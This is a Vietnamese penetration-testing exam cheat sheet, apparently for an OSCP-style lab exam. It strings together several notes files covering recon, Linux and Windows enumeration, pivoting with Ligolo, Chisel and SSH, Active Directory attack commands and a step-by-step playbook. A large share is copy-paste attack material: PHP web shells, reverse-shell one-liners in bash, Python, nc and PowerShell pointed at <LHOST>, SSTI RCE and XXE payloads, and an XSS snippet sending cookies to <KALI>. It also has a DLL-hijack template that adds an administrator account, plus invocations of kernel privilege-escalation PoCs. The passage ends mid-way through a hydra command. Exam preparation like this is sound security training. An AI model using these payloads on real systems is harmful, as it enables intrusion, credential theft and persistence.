ls -lh /home/kali/OnThi_2026/tools/chisel
ls -lh /home/kali/OnThi_2026/tools/windows
ls -lh /home/kali/OnThi_2026/tools/linux
ls -d /home/kali/OnThi_2026/PoC/* | head

# 3. Wordlist (đã giải nén sẵn)
ls -lh /home/kali/OnThi_2026/wordlists/
# hoặc: [ -f /usr/share/wordlists/rockyou.txt ] || sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz

# 4. Tạo thư mục ghi chú
mkdir -p /home/kali/OnThi_2026/notes
```

Mở sẵn:
- `docs/09_CHECKLIST_NGAY-THI.md` (file này)
- `docs/01_RECON_TONG-HOP.md`
- `docs/02_PIVOT_2-LOP.md`
- `docs/03_LINUX_PRIVESC.md`
- `docs/04_WINDOWS_PRIVESC.md`
- `docs/05_AD_ATTACKS.md`
- `docs/06_WEB_CVE_2024-2026.md`

## 1. Quy trình 15 phút đầu

1. Xác định IP Kali, subnet, gateway.
2. `nmap -sn` toàn subnet -> danh sách host.
3. `nmap -p- --min-rate 3000 -T4` từng host DMZ.
4. Với host có web: `whatweb`, `curl -sI`, `gobuster/ffuf`.
5. Với host có SMB: `nxc smb`, `smbclient -L`, `enum4linux`.
6. Ghi chú ngay host nào có gì.

## 2. Checklist từng host

- [ ] Full TCP scan + UDP top ports.
- [ ] Version/OS; lưu `-oA`.
- [ ] Web: paths, source/JS, backup, robots, version, CVE.
- [ ] SMB/FTP/NFS/SNMP/Redis/DB/LDAP (nếu có).
- [ ] Default creds / credential reuse / brute force (timebox).
- [ ] Initial access -> shell.
- [ ] `whoami/id/hostname/ip a` + lưu output.
- [ ] Post-enum: sudo, SUID, cap, cron, service, config, history, network.
- [ ] Privesc -> root/SYSTEM.
- [ ] Flag user + flag root/SYSTEM, chụp ảnh.
- [ ] Tìm creds/subnet mới -> pivot.
- [ ] Cập nhật notes + báo cáo.

## 3. Block copy-paste: Linux enum

```bash
echo "=== ID ==="; id; whoami; hostname
echo "=== OS/KERNEL ==="; uname -a; cat /etc/os-release; cat /proc/version
echo "=== SUDO ==="; sudo -l 2>&1; sudo -V 2>&1 | head -3
echo "=== SUID ==="; find / -perm -4000 -type f 2>/dev/null
echo "=== CAP ==="; getcap -r / 2>/dev/null
echo "=== CRON ==="; cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
echo "=== NET ==="; ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
echo "=== HOME/OPT ==="; ls -la /home /root /opt /tmp /var/backups 2>/dev/null
echo "=== FLAGS ==="; find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' -o -iname 'user.txt' -o -iname 'root.txt' \) 2>/dev/null
```

## 4. Block copy-paste: Windows enum

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ipconfig /all
route print
arp -a
netstat -ano
net user
net localgroup administrators
cmdkey /list
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

PowerShell:

```powershell
powershell -ep bypass -nop
Get-CimInstance Win32_Service | Select Name,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
```

## 5. Block copy-paste: Pivot

```bash
# Ligolo
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
/home/kali/OnThi_2026/tools/ligolo/ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Trên pivot (Linux)
wget http://<KALI>:8000/agent-linux -O /tmp/agent && chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trong ligolo
session
1
ifconfig
start

# Kali route
sudo ip route add <SUBNET>/24 dev ligolo
```

Listener:

```text
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp
listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp
```

Proxychains (khi dùng Chisel/SSH):

```bash
proxychains4 -q nmap -sT -Pn -p- <IP>
proxychains4 -q nxc smb <IP> -u user -p pass
proxychains4 -q impacket-psexec domain/user:pass@<IP>
proxychains4 -q evil-winrm -i <IP> -u user -p pass
proxychains4 -q xfreerdp3 /v:<IP> /u:user /p:pass /cert:ignore
```

## 6. Block copy-paste: AD

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat
```

## 7. Block copy-paste: Flag & evidence

```bash
# Linux
whoami; id; hostname; ip a
cat /home/<user>/local.txt 2>/dev/null
cat /root/proof.txt 2>/dev/null
```

```cmd
whoami /all
hostname
ipconfig /all
type C:\Users\<user>\Desktop\local.txt
type C:\Users\Administrator\Desktop\proof.txt
```

## 8. Block copy-paste: Web

```bash
whatweb -a 3 http://<IP>
curl -skI http://<IP>
curl -sk http://<IP>/robots.txt
curl -sk http://<IP>/.env
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt -x php,html,txt,bak,zip,js,json,config -t 30
ffuf -u http://<IP>/FUZZ -w /usr/share/dirb/wordlists/big.txt -fc 404 -t 30
nikto -h http://<IP> -C all
searchsploit <product> <version>
nuclei -u http://<IP> -tags cve -severity critical,high
```

## 9. Block copy-paste: Linux kernel LPE

```bash
uname -a; cat /proc/version
# CopyFail (local)
python3 /home/kali/OnThi_2026/PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py
# DirtyFrag
# cd /home/kali/OnThi_2026/PoC/dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp
# Fragnesia
# gcc -O2 -w fragnesia.c -o exp && ./exp && /usr/bin/su
# CVE-2024-1086
# cd /home/kali/OnThi_2026/PoC/CVE-2024-1086 && make && ./exploit
# sudo chroot
# ./sudo-chwoot.sh
```

## 10. Block copy-paste: Windows privesc

```cmd
whoami /priv
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
icacls "C:\Program Files"
cmdkey /list
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

## 11. Lỗi thường gặp (đừng mắc)

1. Chỉ scan top 1000 port -> sót port cao (8080, 8090, 5985, 2049, 6379...). Luôn `-p-`.
2. Quên UDP (SNMP, NFS, TFTP).
3. Quên kiểm tra source/JS/backup/config.
4. Quên thử default creds và credential reuse trước khi brute.
5. Brute quá lâu -> quá 5 phút không ra thì chuyển hướng.
6. Quên `sudo -l`, SUID, capabilities, cron.
7. Quên kiểm tra `uname -a` và kernel PoC mới.
8. Quên `whoami /priv` trên Windows.
9. Quên kiểm tra service path/ACL/DLL.
10. Quên đồng bộ giờ Kerberos.
11. Dùng `proxychains nmap -sS` -> lỗi; dùng `-sT`.
12. Quên listener cho reverse shell qua pivot.
13. Quên lưu output/screenshot -> mất bằng chứng báo cáo.
14. Quên kiểm tra `ip a`/`ipconfig` sau khi có shell mới -> không thấy subnet.
15. Quên thử credential tìm được trên tất cả dịch vụ (SSH, SMB, WinRM, RDP, web admin, DB).
16. Quên kiểm tra ADCS (`certipy-ad find`) và BadSuccessor/Certighost.
17. Quên kiểm tra `cmdkey /list`, PowerShell history, unattend.xml.
18. Quên `x86_64-w64-mingw32-gcc` khi build DLL/EXE.
19. Dùng PoC không đúng kiến trúc/phiên bản -> đọc README, kiểm tra version.
20. Reboot máy sau kernel page-cache exploit -> tránh.

## 12. Checklist báo cáo

- [ ] Thông tin chung: IP Kali, danh sách mục tiêu, vai trò.
- [ ] Tổng quan khai thác (methodology OSCP).
- [ ] Từng mục tiêu: recon (nmap), initial access, post-enum, privesc, flag.
- [ ] Hình ảnh: nmap, web, exploit, shell, privesc, flag.
- [ ] Flag: đủ 12 flag (2/máy), ghi rõ đường dẫn.
- [ ] Nguyên nhân + khắc phục (nếu mẫu yêu cầu).
- [ ] Tên file, định dạng theo yêu cầu đề.

## 13. Liên hệ nhanh

- PoC local: `/home/kali/OnThi_2026/PoC/`
- Tool: `/home/kali/OnThi_2026/tools/`
- Tài liệu: `/home/kali/OnThi_2026/docs/`
- Ghi chú: `/home/kali/OnThi_2026/notes/`
- Flag: `/home/kali/OnThi_2026/flags/flags.txt`
- **Playbook từng bước: `docs/12_PLAYBOOK_TUNG-BUOC.md`**
- **Dấu hiệu nhận diện CVE: `docs/13_DAU-HIEU_NHAN-DIEN-CVE.md`**
- **Tunnel SSH/Linux-AD: `docs/14_TUNNEL_SSH_VA_AD.md`**
- **Chisel & SSH -D: `docs/16_CHISEL_VA_SSH_DYNAMIC.md`**
- **Toàn bộ lệnh tool: `docs/15_TOOLS_REFERENCE.md`**


---
# FILE: 10_PAYLOADS_VA_BYPASS.md
---

# 10. PAYLOADS & BYPASS NHANH

## 1. Web shell / reverse shell

### PHP

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_REQUEST['cmd']); ?>
<?php echo shell_exec(base64_decode($_GET['c'])); ?>
<?php $s=fsockopen("<LHOST>",<LPORT>);proc_open("/bin/bash",[$s,$s,$s],$p); ?>
```

### Reverse shell one-liner

```bash
# Bash
bash -c 'bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1'
# Bash (URL encode khi truyền qua webshell)
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F<LHOST>%2F<LPORT>%200%3E%261%27

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<LHOST>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# NC
nc -e /bin/bash <LHOST> <LPORT>
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <LHOST> <LPORT> >/tmp/f

# PHP
php -r '$s=fsockopen("<LHOST>",<LPORT>);proc_open("/bin/bash",[$s,$s,$s],$p);'
```

### Listener

```bash
nc -lvnp <LPORT>
# hoặc
rlwrap nc -lvnp <LPORT>
```

Nâng cấp TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
Ctrl+Z
stty raw -echo; fg
stty rows 40 cols 160
```

### Non-alphanumeric PHP webshell (từ bài cũ)

Tham khảo: https://github.com/cli-ish/non-alphanumeric-webshell

```text
input=$_=[]..1;$_=${$_[6].$_[3].$_[4].$_[3].$_[3]^($_^$_[5]).+1625};$_[0]($_[1]);0=system&1=ls+-la
```

## 2. SSTI

### Jinja2 (Python/Flask)

```text
{{7*7}}
{{config}}
{{''.__class__.__mro__[1].__subclasses__()}}
```

RCE (từ bài cũ):

```text
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

Đọc file:

```text
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("cat /etc/passwd").read()}}{% endif %}{% endfor %}
```

### FreeMarker (Java)

```text
${"freemarker.template.utility.Execute"?new()("id")}
```

### Twig / Smarty

- Twig: `{{['id']|filter('system')}}` (tùy version), `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`.
- Smarty: `{php}system('id');{/php}` (cũ), `{system('id')}`.
- Tham khảo: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection

## 3. XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

Base64 (tránh lỗi ký tự đặc biệt):

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]>
```

Đọc JWT key:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///app/secrets/jwt.key">]>
<root><data>&xxe;</data></root>
```

OOB (nếu blind):

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://<KALI>/xxe.dtd">%xxe;]>
```

## 4. JWT

- Decode: https://jwt.io/ hoặc Python.
- Sửa payload `role: admin`; nếu biết key -> ký lại.
- `alg: none` (thử nếu server cấu hình sai).
- Weak key: crack bằng hashcat `-m 16500` hoặc `jwt_tool`.
- `jwt_tool` (repo `PoC/jwt_tool`):

```bash
python3 jwt_tool.py <JWT> -T
python3 jwt_tool.py <JWT> -C -d /usr/share/wordlists/rockyou.txt
```

- Key lấy từ XXE/LFI -> dùng Python `jwt.encode(payload, key, algorithm='HS256')`.

```python
import jwt
print(jwt.encode({"role":"admin","user":"admin"}, "moonlit-ribbon-signing-key-2026", algorithm="HS256"))
```

## 5. GraphQL

Introspection:

```json
{"query":"{__schema{types{name fields{name}}}}"}
```

Liệt kê mutation:

```json
{"query":"{__schema{mutationType{fields{name args{name type{name}}}}}}"}
```

Gọi mutation ẩn:

```json
{"query":"mutation { hiddenRoleSync(input: {username: \"user\"}) { role } }"}
```

## 6. SQLi

Login bypass:

```text
admin' -- -
admin' OR 1=1 -- -
admin' OR '1'='1' -- -
' OR 1=1 #
```

Union:

```text
' UNION SELECT 1,2,3-- -
' UNION SELECT username,password,3 FROM users-- -
```

Time-based:

```text
' OR SLEEP(5)-- -
'; WAITFOR DELAY '0:0:5'-- -
```

sqlmap:

```bash
sqlmap -r request.txt --batch --dbs
sqlmap -r request.txt --batch --dump -D <db> -T <table>
sqlmap -r request.txt --os-shell
sqlmap -r request.txt --file-read=/etc/passwd
```

## 7. File upload bypass

- Content-Type: `image/jpeg`, `image/png`, `image/gif`, `application/pdf`.
- Extension: `.php`, `.phtml`, `.php5`, `.phar`, `.php.jpg`, `.pjpg`, `.htaccess`.
- Magic bytes: `GIF89a;<?php ... ?>`.
- Double extension: `shell.php.jpg`.
- Null byte (cũ): `shell.php%00.jpg`.
- ZIP upload + zip-slip:

```python
import zipfile
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("../app/evil.dll", open("evil.dll", "rb").read())
```

## 8. LFI / PHP filter chain

```text
php://filter/convert.base64-encode/resource=/etc/passwd
php://filter/convert.base64-encode/resource=config.php
php://filter/convert.base64-encode/resource=../../wp-config.php
```

Filter chain RCE:

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
```

## 9. SSRF / Gopher

```text
http://127.0.0.1:PORT/
http://localhost:PORT/
file:///etc/passwd
gopher://127.0.0.1:6379/_...
```

Gopherus (repo `PoC/Gopherus`) cho Redis/MySQL/FastCGI:

```bash
python3 gopherus.py --exploit redis
```

## 10. XSS / CSRF (tham khảo)

```html
<script>fetch("http://<KALI>:8080/?c="+document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

CSRF form:

```html
<form name="a" action="http://<TARGET>/change-email" method="POST">
  <input name="email" value="a@b.com">
</form>
<script>document.a.submit()</script>
```

## 11. Reverse shell / payload Windows

```powershell
# PowerShell reverse shell
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<LHOST>',<LPORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

```cmd
nc64.exe <LHOST> <LPORT> -e cmd.exe
```

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o evil.exe
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f dll -o evil.dll
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o evil
```

## 12. DLL hijack C template

```c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE h, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
    }
    return TRUE;
}
```

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
```

Nếu cần export:

```def
LIBRARY evil
EXPORTS
    ServiceMain
```

```bash
x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c evil.def -lws2_32
```

## 13. Base64 nhanh

```bash
echo -n 'id' | base64
echo 'aWQ=' | base64 -d
# PowerShell
[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('whoami'))
[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('d2hvYW1p'))
```

## 14. Mẹo encode URL

```bash
python3 -c "import urllib.parse; print(urllib.parse.quote('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'))"
```

## 15. Lưu ý

- Luôn kiểm tra payload trên môi trường lab trước khi dùng.
- Với web shell, thử `?cmd=id` và `?c=id` tùy biến thể.
- Nếu bị WAF: thử URL encode, double encode, đổi Content-Type, chunked, UTF-16LE (React2Shell), padding.
- Lưu request/response để đưa vào báo cáo.


---
# FILE: 11_QUICK_REFERENCE.md
---

# 11. QUICK REFERENCE (1 TRANG)

## Vào phòng

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026 && ./check_env.sh
mkdir -p notes flags
```

## Per host

```bash
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp <IP>
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
nmap -Pn -n -p$ports -sCV -O --script default,vuln -oA services <IP>
nmap -Pn -sU --top-ports 100 -sV -oA udp <IP>
```

## Web

```bash
whatweb -a 3 http://<IP>
curl -skI http://<IP>
gobuster dir -u http://<IP> -w /usr/share/dirb/wordlists/common.txt -x php,bak,zip,js,json -t 30
ffuf -u http://<IP>/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt -fc 404
wpscan --url http://<IP>/blog/ -e ap,p,cb,dbe,bf,u
searchsploit <product> <version>
```

**Quan sát:** `Server`, `X-Powered-By`, cookie, meta generator, path (`/wp-content`, `/_next/`, `/certsrv/`, `/manager/html`, `/script`), lỗi (`Whitelabel`, `Whoops`, `Werkzeug`, `ASP.NET`), form upload/fetch/ping/template, JWT, GraphQL, S3.

## Linux privesc

```bash
id; uname -a; sudo -l; sudo -V | head -3
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
```

- `sudo -l` + GTFOBins
- SUID/cap
- kernel: CopyFail -> DirtyFrag -> Fragnesia -> DirtyClone -> CVE-2024-1086
- `sudo -V` 1.9.14-1.9.17 -> CVE-2025-32463
- creds/config/history/NFS/docker

## Windows privesc

```cmd
whoami /all
whoami /priv
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
icacls "C:\Program Files"
accesschk.exe -uwcqv "Everyone" *
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

- SeImpersonate -> GodPotato/PrintSpoofer
- service unquoted/weak ACL/binary
- DLL hijack
- AlwaysInstallElevated
- creds (unattend, PS history, cmdkey)
- build -> RoguePlanet/TrustedHive/Dark Elevator/CLFS/afd.sys

## Pivot

```bash
# Ligolo
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up
ligolo-proxy -selfcert
# agent: ./agent-linux -connect <KALI>:11601 -ignore-cert -retry &
# session -> 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo
# listener
listener_add --addr 0.0.0.0:4444 --to 127.0.0.1:4444 --tcp

# SSH
ssh -D 1080 -N -f user@pivot
ssh -o ProxyCommand="ssh -W %h:%p user@pivot1" -D 1081 -N -f user@pivot2
ssh -L 127.0.0.1:445:DC:445 user@pivot -N -f
ssh -R 0.0.0.0:4444:127.0.0.1:4444 user@pivot -N -f

# Chisel
chisel server -p 8000 --reverse --socks5
chisel client <KALI>:8000 R:socks
chisel server -p 8000 --reverse
chisel client <KALI>:8000 R:4445:DC:445
```

## AD

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

- ESC1/ESC8/ESC17 -> certipy
- Server 2025 -> BadSuccessor
- ADCS + patch < 7/2026 -> Certighost
- LDAP signing + patch < 10/2026 -> LDAP Switcheroo
- SMB signing off -> NTLM Reflection
- ACL/RBCD/delegation/DCSync

## Flag

```bash
# Linux
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' \) 2>/dev/null
# Windows
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

```bash
whoami; id; hostname; ip a; cat flag
```


---
# FILE: 12_PLAYBOOK_TUNG-BUOC.md
---

# 12. PLAYBOOK TỪNG BƯỚC: TỪ 0 -> 12 FLAG

> Tài liệu này là "kịch bản thao tác" đầy đủ. Khi vào phòng thi, mở file này và làm theo thứ tự.
> Khi cần tra dấu hiệu CVE: xem `13_DAU-HIEU_NHAN-DIEN-CVE.md`.
> Khi cần tunnel SSH/Linux-AD: xem `14_TUNNEL_SSH_VA_AD.md`.
> Khi cần lệnh tool: xem `15_TOOLS_REFERENCE.md`.

## 0. Chuẩn bị 5 phút đầu

```bash
source /home/kali/OnThi_2026/env.sh
cd /home/kali/OnThi_2026
./check_env.sh
mkdir -p notes flags
export IP=192.168.x.11        # đổi theo đề
```

- Ghi chú: `notes/notes.md`, flag: `flags/flags.txt`.
- Mở sẵn 4 terminal: recon, exploit, listener, notes.
- Nguyên tắc: **Recon -> Enum -> Exploit -> Post-enum -> Privesc -> Flag -> Pivot**.
- Timebox: 1 hướng quá 5-10 phút không tiến triển -> ghi chú, đổi hướng.

## 1. Phase 0 - Network map (5-10 phút)

```bash
ip a; ip route; cat /etc/resolv.conf
arp-scan -l
nmap -sn 192.168.88.0/24 -oG notes/hosts.txt
grep -E 'Up|open' notes/hosts.txt
```

**Dấu hiệu / quyết định:**
- Cùng subnet Kali = DMZ. Ghi lại tất cả host.
- Nếu chỉ thấy 1-2 host DMZ -> đó là điểm vào.
- Nếu có nhiều host -> scan toàn bộ, ưu tiên web/service trước.

## 2. Phase 1 - Recon DMZ (10-15 phút)

### 2.1 Scan cổng từng host

```bash
mkdir -p notes/scans_$IP && cd notes/scans_$IP
nmap -Pn -n -p- --min-rate 3000 -T4 -oA all_tcp $IP
ports=$(grep -oP '\d+(?=/open)' all_tcp.nmap | sort -n | paste -sd,)
nmap -Pn -n -p$ports -sCV -O --version-all --script default,vuln -oA services $IP
nmap -Pn -sU --top-ports 100 -sV --version-light -oA udp $IP
```

### 2.2 Quan sát gì trong kết quả nmap?

| Thấy | Nghĩa là | Bước tiếp theo |
|---|---|---|
| `Apache/2.4.58`, `nginx`, `IIS`, `Tomcat`, `Jetty` | Web server | whatweb, curl, gobuster, CVE web |
| `OpenSSH 9.6p1 Ubuntu` | Linux SSH | thử creds/keys, hydra (timebox) |
| `vsftpd`, `ProFTPD`, `Wing FTP` | FTP | anonymous, creds, CVE |
| `Samba`, `microsoft-ds` | SMB | `nxc smb`, shares, users, relay |
| `rpcbind`, `nfs` | NFS | `showmount -e`, mount |
| `snmpd` | SNMP | `snmpwalk -v2c -c public` |
| `redis` | Redis | `redis-cli`, unauth |
| `mysql`, `mssql`, `postgresql` | DB | default creds, nxc |
| `ldap`, `kerberos`, `msrpc` | AD DC | nxc ldap, bloodhound, certipy |
| `WinRM`, `ms-wbt-server` | WinRM/RDP | nxc winrm/rdp, evil-winrm |
| `Jenkins`, `GitLab`, `TeamCity`, `Roundcube` | App | CVE tương ứng |
| Port lạ 8080/8090/8181/9000/5000 | Web/app | curl, whatweb, gobuster |

### 2.3 Web recon (không vhost/subdomain)

```bash
whatweb -a 3 http://$IP
curl -skI http://$IP
curl -sk http://$IP/robots.txt
curl -sk http://$IP/.git/HEAD
curl -sk http://$IP/.env
curl -sk http://$IP | head -100
nikto -h http://$IP -C all -o nikto.txt
gobuster dir -u http://$IP -w /usr/share/dirb/wordlists/common.txt \
  -x php,html,txt,bak,old,zip,tar,gz,js,json,xml,config,php.bak -t 30 -o gobuster.txt
ffuf -u http://$IP/FUZZ -w /home/kali/OnThi_2026/wordlists/seclists/raft-small-words.txt \
  -fc 404 -t 30 -o ffuf.json
feroxbuster -u http://$IP -w /home/kali/OnThi_2026/wordlists/seclists/raft-medium-directories.txt \
  -x php,txt,bak,zip,js,json -o ferox.txt
```

**Quan sát gì trong web recon?**

1. **Header**: `Server`, `X-Powered-By`, `X-AspNet-Version`, `Set-Cookie`, `X-Generator`.
2. **HTML**: `<meta name="generator">`, title, comment, link CSS/JS, form action, hidden input, upload form.
3. **Cookie**: `PHPSESSID` (PHP), `JSESSIONID` (Java/Tomcat), `ASP.NET_SessionId`, `CraftSessionId`, `auth_token` (JWT), `_gitlab_session`, `roundcube_sessid`.
4. **Path ẩn**: `/admin`, `/backend`, `/api`, `/graphql`, `/uploads`, `/backup`, `/db`, `/blog`, `/cms`, `/manager/html`, `/script`, `/certsrv/`, `/developmentserver/metadatauploader`, `/_next/`, `/static/`, `/actuator`, `/swagger`.
5. **File nhạy cảm**: `.env`, `.git/HEAD`, `config.php`, `config.php.bak`, `wp-config.php.bak`, `db.sql`, `backup.zip`, `*.kdbx`, `*.pdf`, `Notice.txt`.
6. **JS**: endpoint ẩn, token, S3 bucket, internal URL.
7. **Lỗi**: `Whitelabel Error Page` (Spring), `Whoops` (Laravel), `Werkzeug`/`Flask`, `Django`, `Apache Tomcat`, `IIS`, `ASP.NET`, `Next.js`.
8. **Chức năng**: login, register, upload, fetch URL, ping/diagnostics, template editor, export/import, API.

**Quyết định nhanh:**

| Dấu hiệu | Hướng |
|---|---|
| WordPress (`/wp-content`, `wp-login.php`) | `wpscan -e ap,p,cb,dbe,bf,u`; `wp-config.php.bak`; plugin CVE |
| Drupal (`/sites/default/files`, `Drupal`) | droopescan, Drupalgeddon2, module CVE |
| Joomla (`/administrator`, `option=com_`) | joomscan, CVE-2023-23752, template webshell |
| Next.js (`/_next/`, `Next.js`) | CVE-2025-29927, CVE-2025-55182 |
| IIS + ASP.NET (`X-AspNet-Version`, `.aspx`) | CVE-2026-142748 NemesIIS |
| PHP + `session.upload_progress` | CVE-2026-109618 PHP2Shell |
| Tomcat (`JSESSIONID`, `/manager/html`) | default tomcat:s3cret, WAR, CVE-2025-24813 |
| Jenkins (`X-Jenkins`, `/script`) | CVE-2024-23897, script console |
| GitLab (`_gitlab_session`) | CVE-2026-85706 |
| Roundcube (`roundcube_sessid`) | CVE-2025-49113 |
| Craft CMS (`CraftSessionId`) | CVE-2025-32432 |
| TeamCity (`/login.html`, 8111) | CVE-2024-27198 |
| CrushFTP | CVE-2024-4040 |
| ServiceNow (`/login.do`) | CVE-2024-4879 |
| SAP NetWeaver (50000, `/irj/portal`) | CVE-2025-31324 |
| Upload form | đổi Content-Type, double extension, webshell |
| Fetch URL / ping | SSRF, command injection |
| XML upload | XXE |
| Template editor | SSTI/PHP eval/webshell |
| JWT cookie | decode, sửa role, weak key |
| GraphQL | introspection, hidden mutation |
| S3 URL trong source | `curl https://bucket.s3.amazonaws.com/` |

## 3. Phase 2 - Initial access DMZ (15-30 phút)

### 3.1 Nếu là CVE web đã biết

```bash
# Kiểm tra version chính xác
curl -sk http://$IP/ | grep -iE 'version|generator|powered'
searchsploit <product> <version>
nuclei -u http://$IP -tags cve -severity critical,high
# Chạy PoC tương ứng trong /home/kali/OnThi_2026/PoC/...
```

**Xác nhận:** PoC trả về marker/output lạ, shell `id`, hoặc file webshell truy cập được.
**Nếu PoC không chạy:** kiểm tra version, dependency, tham số, đường dẫn; thử PoC khác trong repo.

### 3.2 Nếu là login form

```bash
# Bypass SQLi
admin' -- -
admin' OR 1=1 -- -
' OR '1'='1' -- -
# Default creds
admin/admin, admin/password, admin/admin123, admin/123456
# Hydra timebox
timeout 300 hydra -l admin -P /home/kali/OnThi_2026/wordlists/top1k.txt \
  http://$IP/login.php -s 80 \
